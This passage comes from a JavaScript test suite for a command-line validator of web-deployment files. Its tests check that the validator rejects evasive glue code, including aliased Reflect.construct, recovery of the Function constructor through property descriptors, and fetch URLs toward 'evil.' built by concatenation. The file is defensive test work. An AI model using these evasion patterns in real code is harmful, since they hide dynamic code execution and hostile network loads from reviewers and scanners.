      ].join('\n') + '\n',
    ),
  });
  const wrapperResult = runCli(['--root', wrapperPages]);
  assert.equal(wrapperResult.status, 0, `${wrapperResult.stdout}\n${wrapperResult.stderr}`);
});

test('Kimi tri-state alias, Object alias descriptor and numeric provenance vectors rejected in glue and inline HTML', (t) => {
  const rootDir = tempDir(t, 'kimi-tri-object-numeric');
  const good = 'const good = new URL("d2s_web_bg.wasm", import.meta.url);';
  const rejects = [
    // Family 1: unknown alias/construct receivers must be rejected unless
    // provably non-Reflect inert literal/object.
    {
      name: 'function-return-reflect-alias',
      js: `function get(){return Reflect;} const R=get(); R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected/,
      forbid: ['class {}'],
    },
    {
      name: 'nested-function-mutates-outer-alias',
      js: `let R={};function get(){R=Reflect;} get();R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected/,
      forbid: ['class {}'],
    },
    {
      name: 'member-object-reflect-alias',
      js: `const o={R:Reflect};const R=o.R;R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected/,
      forbid: ['class {}'],
    },
    {
      name: 'ambiguous-conditional-reflect-alias',
      js: `const R=globalThis.flag ? {} : Reflect; R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected|Reflect access/,
      forbid: ['class {}'],
    },
    {
      name: 'conditional-clear-is-ambiguous',
      js: `let R=Reflect; if (globalThis.flag) R={}; R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected/,
      forbid: ['class {}'],
    },
    // Family 2: Object aliases/globalThis.Object descriptor recovery.
    {
      name: 'object-alias-get-own-property-descriptor',
      js: `const O=Object; const F=O.getOwnPropertyDescriptor(O.getPrototypeOf(function(){}),"constructor").value;F("return 42")(); ${good}`,
      expect: /Object alias\/global-object|descriptor\/property-definition|Object member API/,
      forbid: ['constructor', 'return 42'],
    },
    {
      name: 'globalthis-object-get-own-property-descriptor',
      js: `const F=globalThis.Object.getOwnPropertyDescriptor(globalThis.Object.getPrototypeOf(function(){}),"constructor").value; ${good}`,
      expect: /Object alias\/global-object|descriptor\/property-definition/,
      forbid: ['constructor'],
    },
    {
      name: 'object-alias-basic-member',
      js: `const O=Object; const x=O.is(1,1); ${good}`,
      expect: /Object alias\/global-object/,
      forbid: [],
    },
    {
      name: 'descriptor-extracted-not-wrapper',
      js: `const g = Object.getOwnPropertyDescriptor; ${good}`,
      expect: /descriptor\/property-definition|Object member API/,
    },
    {
      name: 'object-get-own-property-names',
      js: `const names=Object.getOwnPropertyNames(Object.prototype); ${good}`,
      expect: /Object member API|descriptor\/property-definition/,
    },
    // Family 3: property/method names alone never imply numeric values.
    {
      name: 'arbitrary-written-object-concat',
      js: `const a={written:"evil."}, b={written:"wasm"}; fetch(a.written+b.written); ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'arbitrary-length-string-concat',
      js: `const s=({length:"evil."}); fetch(s.length+"wasm"); ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'arbitrary-byte-length-concat',
      js: `const s=({byteLength:"evil."}); fetch(s.byteLength+"wasm"); ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'custom-indexof-string-return',
      js: `const o={indexOf:()=>"evil."}; fetch(o.indexOf("x")+"wasm"); ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'custom-char-code-at-string-return',
      js: `const o={charCodeAt:()=>"evil."}; fetch(o.charCodeAt(0)+"wasm"); ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'custom-code-point-at-string-return',
      js: `const o={codePointAt:()=>"evil."}; fetch(o.codePointAt(0)+"wasm"); ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'custom-search-string-return',
      js: `const o={search:()=>"evil."}; fetch(o.search("x")+"wasm"); ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'template-arbitrary-written-object',
      js: `const a={written:"evil."}, b={written:"wasm"}; fetch(\`${'${a.written}${b.written}'}\`); ${good}`,
      expect: /dynamic template literal/,
      forbid: ['evil.', 'evil', 'wasm'],
    },
    {
      name: 'fake-passStringToWasm0-name-only',
      js: `function passStringToWasm0(arg){ const buf={length:"evil."}; const ptr=0; return ptr + buf.length; } ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
    {
      name: 'fake-isMimeLike-name-only',
      js: `function isMimeLike(text){ const parameter={indexOf:()=>"evil."}; return parameter.indexOf("=") + 1; } ${good}`,
      expect: /dynamic (?:concatenation|string concatenation)/,
      forbid: ['evil.', 'evil'],
    },
  ];
  for (const testCase of rejects) {
    // Glue file form.
    const pages = join(rootDir, `glue-${testCase.name}`);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(`${testCase.js}\n`) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `glue ${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_(?:MODULE_SHAPE|WASM_REF)\]/);
    assert.match(result.stderr, testCase.expect, `glue ${testCase.name}`);
    for (const forbidden of testCase.forbid ?? []) {
      assert.ok(!result.stderr.includes(forbidden), `glue ${testCase.name}: must not echo ${forbidden}`);
    }
    // Inline HTML module form.
    const inlinePages = join(rootDir, `inline-${testCase.name}`);
    const html = `<script type="module">import("./d2s_web.js"); ${testCase.js}</script>`;
    writeValidPages(inlinePages, { 'index.html': Buffer.from(html) });
    const inlineResult = runCli(['--root', inlinePages]);
    assert.equal(inlineResult.status, 1, `inline ${testCase.name}: ${inlineResult.stdout}\n${inlineResult.stderr}`);
    assert.match(inlineResult.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/);
    assert.match(inlineResult.stderr, testCase.expect, `inline ${testCase.name}`);
    for (const forbidden of testCase.forbid ?? []) {
      assert.ok(!inlineResult.stderr.includes(forbidden), `inline ${testCase.name}: must not echo ${forbidden}`);
    }
  }

  // Definite clear to inert object literal remains a provably non-Reflect
  // receiver (existing contract), and plain numeric arithmetic passes.
  const positivePages = join(rootDir, 'positive-clear-and-arithmetic');
  writeValidPages(positivePages, {
    'd2s_web.js': Buffer.from(
      `let R=Reflect; R={a:1}; R.construct(class {},[]); const n=1+2; ${good}\n`,
    ),
  });
  const positive = runCli(['--root', positivePages]);
  assert.equal(positive.status, 0, `${positive.stdout}\n${positive.stderr}`);

  // Object alias negative control for property definition and wrapper name.
  const definePages = join(rootDir, 'object-define-alias');
  writeValidPages(definePages, {
    'd2s_web.js': Buffer.from(`const O=Object; O.defineProperty(function(){}, "x", {}); ${good}\n`),
  });
  const defineResult = runCli(['--root', definePages]);
  assert.equal(defineResult.status, 1);
  assert.match(defineResult.stderr, /Object alias\/global-object|descriptor\/property-definition/);
});
